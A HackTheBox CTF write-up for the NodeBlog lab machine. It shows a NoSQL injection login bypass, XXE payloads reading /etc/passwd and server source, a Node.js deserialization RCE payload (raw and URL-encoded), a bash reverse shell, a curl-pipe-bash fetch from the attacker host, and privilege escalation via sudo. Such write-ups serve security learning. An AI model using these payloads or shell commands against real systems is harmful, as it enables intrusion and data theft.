---
title: "NodeBlog HackTheBox Writeup: NoSQL Injection, XXE and Deserialization"
description: >-
  NodeBlog HackTheBox Easy Linux machine writeup covering NoSQL Injection
  (Authentication Bypass), XXE File Read, NodeJS Deserialization Attack (IIFE
  Abusing), Mongo Database Enumeration, with practical
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - nodeblog
  - nosql-injection-authentication-bypass
  - xxe-file-read
  - nodejs-deserialization-attack-iife-abusing
  - mongo-database-enumeration
  - penetration-testing
  - privilege-escalation
---

# NodeBlog

{% embed url="https://app.hackthebox.com/machines/NodeBlog" %}

{% hint style="warning" %}
**Skills:**

* NoSQL Injection (Authentication Bypass)
* XXE File Read
* NodeJS Deserialization Attack (IIFE Abusing)
* Mongo Database Enumeration
{% endhint %}

## Reconnaissance

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2881).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.11.139
```

<figure><img src="../../../.gitbook/assets/image (2882).png" alt=""><figcaption></figcaption></figure>

Port version scan with Nmap 22.5000

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,5000 10.10.11.139 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2883).png" alt=""><figcaption></figcaption></figure>

### Port 5000 Analysis - NodeJS Application

<figure><img src="../../../.gitbook/assets/image (2884).png" alt=""><figcaption></figcaption></figure>

* An administration panel is discovered.
* The `admin` user is valid.

<figure><img src="../../../.gitbook/assets/image (2885).png" alt=""><figcaption></figcaption></figure>

## NoSQL Injection Vulnerability (Authentication Bypass)

Intercepting the request with Burp Suite.

<figure><img src="../../../.gitbook/assets/image (2886).png" alt=""><figcaption></figcaption></figure>

Test classic injection payloads:

```bash
username=admin&password[$ne]=toto
```

This does not work.

Convert to JSON and change the `Content-Type` to `application/json`:

```sql
{
  "user": "admin",
  "password": { "$ne": null }
}
```

Result: Authentication successful!

<figure><img src="../../../.gitbook/assets/image (2887).png" alt=""><figcaption></figcaption></figure>

## Exploitation of the XXE Injection vulnerability

<figure><img src="../../../.gitbook/assets/image (2888).png" alt=""><figcaption></figcaption></figure>

Upload of a TXT file: refused, only XML files are accepted.

```
Hello this is a test
```

<figure><img src="../../../.gitbook/assets/image (2889).png" alt=""><figcaption></figcaption></figure>

Format requis :

```xml
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>Example Markdown</markdown>
</post>
```

<figure><img src="../../../.gitbook/assets/image (2890).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2892).png" alt=""><figcaption></figcaption></figure>

Sending an XML file containing an external entity to read `/etc/passwd`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ 
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>&xxe;</markdown>
</post>
```

Result: The contents of `/etc/passwd` are displayed.

<figure><img src="../../../.gitbook/assets/image (2893).png" alt=""><figcaption></figcaption></figure>

* Discovery of a user `admin`.

<figure><img src="../../../.gitbook/assets/image (2894).png" alt=""><figcaption></figcaption></figure>

Injection to read `/opt/blog/server.js` and identify stored credentials.

<figure><img src="../../../.gitbook/assets/image (2895).png" alt=""><figcaption></figcaption></figure>

```bash
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ 
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///opt/blog/server.js" >]>
<post>
    <title>Example Post</title>
    <description>Example Description</description>
    <markdown>&xxe;</markdown>
</post>
```

<figure><img src="../../../.gitbook/assets/image (2896).png" alt=""><figcaption></figcaption></figure>

## Leveraging NodeJS deserialization

* Discovered a function that deserializes session cookies.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (2897).png" alt=""><figcaption></figcaption></figure></div>

Creating a Payload:

{% code overflow="wrap" %}
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ping -c 1 10.10.14.61', function(error, stdout, stderr) { console.log(stdout) }); }()"}
```
{% endcode %}

Listening to ICMP traffic with:

```bash
tcpdump -i tun0 icmp -n
```

* Url Encode:

<figure><img src="../../../.gitbook/assets/{BAFDCE09-9711-4185-BB24-4A0E4DAC5F49}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```bash
%7b%22%72%63%65%22%3a%22%5f%24%24%4e%44%5f%46%55%4e%43%24%24%5f%66%75%6e%63%74%69%6f%6e%28%29%7b%72%65%71%75%69%72%65%28%27%63%68%69%6c%64%5f%70%72%6f%63%65%73%73%27%29%2e%65%78%65%63%28%27%70%69%6e%67%20%2d%63%20%31%20%31%30%2e%31%30%2e%31%34%2e%32%38%27%2c%20%66%75%6e%63%74%69%6f%6e%28%65%72%72%6f%72%2c%20%73%74%64%6f%75%74%2c%20%73%74%64%65%72%72%29%20%7b%20%63%6f%6e%73%6f%6c%65%2e%6c%6f%67%28%73%74%64%6f%75%74%29%20%7d%29%3b%20%7d%28%29%22%7d
```
{% endcode %}

Construction of an RCE via URL Encoding and injection into cookies.

<figure><img src="../../../.gitbook/assets/image (2899).png" alt=""><figcaption></figcaption></figure>

```bash
tcpdump -i tun0 icmp -n
```

<figure><img src="../../../.gitbook/assets/image (2900).png" alt=""><figcaption></figcaption></figure>

### RCE - Vulnerability Deserialization (nodejs)

Creating a `index.html` reverse shell script:

```bash
#!/bin/bash 
bash -i >& /dev/tcp/10.10.14.61/443 0>&1
```

Starting an HTTP server:

```bash
python3 -m http.server 80
```

Listening:

```bash
nc -nlvp 443
```

#### Sending the Payload :

{% code overflow="wrap" %}
```javascript
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://10.10.14.61 | bash', function(error, stdout, stderr) { console.log(stdout) }); }()"}
```
{% endcode %}

* Url Encode:

{% code overflow="wrap" %}
```
%7b%22%72%63%65%22%3a%22%5f%24%24%4e%44%5f%46%55%4e%43%24%24%5f%66%75%6e%63%74%69%6f%6e%28%29%7b%72%65%71%75%69%72%65%28%27%63%68%69%6c%64%5f%70%72%6f%63%65%73%73%27%29%2e%65%78%65%63%28%27%63%75%72%6c%20%68%74%74%70%3a%2f%2f%31%30%2e%31%30%2e%31%34%2e%36%31%20%7c%20%62%61%73%68%27%2c%20%66%75%6e%63%74%69%6f%6e%28%65%72%72%6f%72%2c%20%73%74%64%6f%75%74%2c%20%73%74%64%65%72%72%29%20%7b%20%63%6f%6e%73%6f%6c%65%2e%6c%6f%67%28%73%74%64%6f%75%74%29%20%7d%29%3b%20%7d%28%29%22%7d
```
{% endcode %}

Result: Shell access obtained.

<figure><img src="../../../.gitbook/assets/{CB6EA705-F2D9-4542-971F-3B1D69444078}.png" alt=""><figcaption></figcaption></figure>

### Flag user.txt :)

<figure><img src="../../../.gitbook/assets/{FACA0D49-E8B1-4BC8-9B44-700ECB4257D2}.png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### Mongo Database Enumeration

<figure><img src="../../../.gitbook/assets/image (2901).png" alt=""><figcaption></figcaption></figure>

Connection to MongoDB database (port 27017 open):

```bash
mongo
show dbs
use blog
show tables
db.users.find()
```

<figure><img src="../../../.gitbook/assets/{441FD16F-EA2F-475A-880B-885A5078D262}.png" alt="" width="563"><figcaption></figcaption></figure>

* user: admin
* password : IppsecSaysPleaseSubscribe

<figure><img src="../../../.gitbook/assets/{B0D869E1-98AD-45C8-A37A-0CD27A912A0D}.png" alt=""><figcaption></figcaption></figure>

### Sudo (ALL:ALL)

Checking sudo privileges:

```bash
sudo -l
```

Result: the admin user can run `sudo su` without a password.

<figure><img src="../../../.gitbook/assets/{2821239A-231F-4C9C-AA64-355C2E6C41C6}.png" alt=""><figcaption></figcaption></figure>

Passage en root :

```bash
sudo su
```

<figure><img src="../../../.gitbook/assets/{AB86238C-A02B-4D9F-994E-B6A19AF2CB61}.png" alt="" width="563"><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/{0F6DAC41-586A-43A2-9397-BD19E9AE9317}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{69843223-DFF0-46EB-B85C-B1E9FB04275A}.png" alt="" width="338"><figcaption></figcaption></figure>
